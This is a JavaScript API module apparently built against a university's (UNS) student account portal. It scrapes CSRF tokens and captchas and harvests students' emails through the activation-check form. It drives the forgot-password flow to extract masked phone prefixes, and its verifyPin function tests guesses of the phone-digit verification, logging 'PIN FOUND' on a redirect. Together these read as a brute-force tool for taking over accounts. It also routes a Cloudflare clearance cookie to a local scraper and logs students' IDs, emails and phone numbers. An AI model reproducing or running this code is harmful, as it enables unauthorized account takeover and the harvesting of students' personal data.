import axios from 'axios';

export const fetchSession = async (url = '/uns-site/site') => {
    const response = await axios.get(url, { timeout: 15000 });
    const html = response.data;
    if (typeof html !== 'string') {
        throw new Error('Respons server UNS tidak valid.');
    }
    const parser = new DOMParser();
    const doc = parser.parseFromString(html, 'text/html');

    const tokenInput = doc.querySelector('input[name="YII_CSRF_TOKEN"]');
    const token = tokenInput ? tokenInput.value : null;

    let imgSrc = null;
    const captchaImg = doc.querySelector('.captcha-widget-group img') || doc.querySelector('img[src*="captcha"]');

    if (captchaImg) {
        imgSrc = captchaImg.getAttribute('src');
    }

    let captchaImage = null;
    if (imgSrc) {
        captchaImage = imgSrc.startsWith('/') ? `/uns-site${imgSrc}` : `/uns-site/${imgSrc}`;
    }

    if (!token || !captchaImage) {
        throw new Error('Gagal mengambil sesi atau captcha dari server UNS.');
    }

    return { token, captchaImage };
};

const LOCAL_PDDIKTI_BASE = 'http://127.0.0.1:5001';

export const searchStudents = async (query) => {
    try {
        let response = await axios.get(`/api-local-pddikti/search`, {
            params: { q: query }
        });
        if (typeof response.data === 'string') {
            response = await axios.get(`${LOCAL_PDDIKTI_BASE}/search`, {
                params: { q: query }
            });
        }
        return Array.isArray(response.data) ? response.data : [];
    } catch (err) {
        const msg = err?.response?.data?.message;
        if (msg) {
            throw new Error(msg);
        }
        throw new Error('Server PDDIKTI lokal (port 5001) belum berjalan atau gagal diakses.');
    }
};

export const setPddiktiClearance = async (cfClearance, userAgent) => {
    let response = await axios.post('/api-local-pddikti/config', {
        cf_clearance: cfClearance,
        user_agent: userAgent
    });
    if (typeof response.data === 'string') {
        response = await axios.post(`${LOCAL_PDDIKTI_BASE}/config`, {
            cf_clearance: cfClearance,
            user_agent: userAgent
        });
    }
    return response.data;
};

export const saveSearchHistory = async ({ nim, email, phoneNumber }) => {
    await axios.post('/api/history', { nim, email, phoneNumber });
};

export const verifyAdminCredentials = async (username, password) => {
    const response = await axios.post('/api/admin/verify', { username, password });
    return response.data;
};

export const fetchSearchHistory = async (adminToken) => {
    const response = await axios.get('/api/history', {
        headers: { 'x-admin-token': adminToken }
    });
    return Array.isArray(response.data?.items) ? response.data.items : [];
};

export const deleteSearchHistory = async (adminToken, id = null) => {
    const url = id ? `/api/history?id=${encodeURIComponent(id)}` : '/api/history';
    const response = await axios.delete(url, {
        headers: { 'x-admin-token': adminToken }
    });
    return Array.isArray(response.data?.items) ? response.data.items : [];
};

export const trackPageVisit = async (visitPath = '/') => {
    let visitorId = localStorage.getItem('visitor_id');
    if (!visitorId) {
        visitorId = typeof crypto?.randomUUID === 'function'
            ? crypto.randomUUID()
            : `${Date.now()}-${Math.random().toString(36).slice(2)}`;
        localStorage.setItem('visitor_id', visitorId);
    }
    await axios.post('/api/analytics/visit', { visitorId, path: visitPath });
};

export const fetchAnalytics = async (adminToken) => {
    const response = await axios.get('/api/analytics', {
        headers: { 'x-admin-token': adminToken }
    });
    return response.data;
};

export const resetAnalytics = async (adminToken) => {
    const response = await axios.delete('/api/analytics', {
        headers: { 'x-admin-token': adminToken }
    });
    return response.data;
};

export const checkActivation = async (csrfToken, nim, captcha) => {
    const formData = new URLSearchParams();
    formData.append('YII_CSRF_TOKEN', csrfToken);
    formData.append('FormCekAktivasi[nimnip]', nim);
    formData.append('FormCekAktivasi[captcha]', captcha);

    const response = await axios.post('/uns-site/site', formData);
    const html = response.data;
    const parser = new DOMParser();
    const doc = parser.parseFromString(html, 'text/html');

    const alertedDiv = doc.querySelector('.alert-success');

    if (alertedDiv) {
        const text = alertedDiv.innerText.replace('×', '').trim();
        const emailMatch = text.match(/alamat\s+([a-zA-Z0-9._-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,6})/);
        return {
            success: true,
            message: text,
            email: emailMatch ? emailMatch[1] : null
        };
    } else {
        const errorDiv = doc.querySelector('.alert-error') || doc.querySelector('.alert-danger');
        const fieldError = doc.querySelector('.errorMessage');

        let message = 'Status tidak diketahui.';
        if (errorDiv) {
            message = errorDiv.innerText.replace('×', '').trim();
        } else if (fieldError) {
            message = "Validasi Gagal: " + fieldError.innerText;
        }

        return { success: false, message };
    }
};

export const submitForgotPassword = async (csrfToken, email, captcha) => {
    const formData = new URLSearchParams();
    formData.append('YII_CSRF_TOKEN', csrfToken);
    formData.append('FormLupaPasswordEmail[email]', email);
    formData.append('FormLupaPasswordEmail[captcha]', captcha);

    const response = await axios.post('/uns-site/site/lupaPassword', formData);
    const html = response.data;
    const parser = new DOMParser();
    const doc = parser.parseFromString(html, 'text/html');

    const isVerifPage = doc.querySelector('form[action*="verifikasiNoHp"]') || html.includes('FormVerifikasiHpLupaPassword');

    if (isVerifPage) {
        const newToken = doc.querySelector('input[name="YII_CSRF_TOKEN"]')?.value;

        const addonMatch = html.match(/class="input-group-addon"[^>]*>\s*([+\d]{5,15})[xX*]+\s*</i);
        let phonePrefix = null;

        if (addonMatch && addonMatch[1]) {
            phonePrefix = addonMatch[1];
        } else {
            const genericMatch = html.match(/([+\d]{5,15})[xX*]{3,}/);
            if (genericMatch && genericMatch[1]) {
                phonePrefix = genericMatch[1];
            }
        }

        return {
            success: true,
            token: newToken,
            phonePrefix
        };
    } else {
        const errorDiv = doc.querySelector('.errorMessage') || doc.querySelector('.alert-danger');
        const message = errorDiv ? errorDiv.innerText : "Captcha atau Email salah.";
        return { success: false, message };
    }
};

export const verifyPin = async (csrfToken, pin) => {
    const formData = new URLSearchParams();
    formData.append('YII_CSRF_TOKEN', csrfToken);
    formData.append('FormVerifikasiHpLupaPassword[digit_terakhir_hp]', pin);

    try {
        // Use native fetch with redirect: 'manual' to detect 302 directly
        const response = await fetch('/uns-site/site/lupaPassword/verifikasiNoHp', {
            method: 'POST',
            body: formData,
            headers: {
                'Content-Type': 'application/x-www-form-urlencoded',
            },
            redirect: 'manual', // DO NOT follow redirects!
            credentials: 'include' // Include cookies
        });

        // If status is redirect (3xx), PIN is CORRECT!
        if (response.status >= 300 && response.status < 400) {
            console.log(`✅ PIN ${pin} FOUND! Status: ${response.status}`);
            return true;
        }

        // If type is 'opaqueredirect', it means a redirect happened (browsers hide details)
        if (response.type === 'opaqueredirect') {
            console.log(`✅ PIN ${pin} FOUND! (opaqueredirect)`);
            return true;
        }

        // Status 200 means page reloaded = PIN wrong
        return false;

    } catch (err) {
        console.error(`Error checking PIN ${pin}:`, err);
        return false;
    }
};
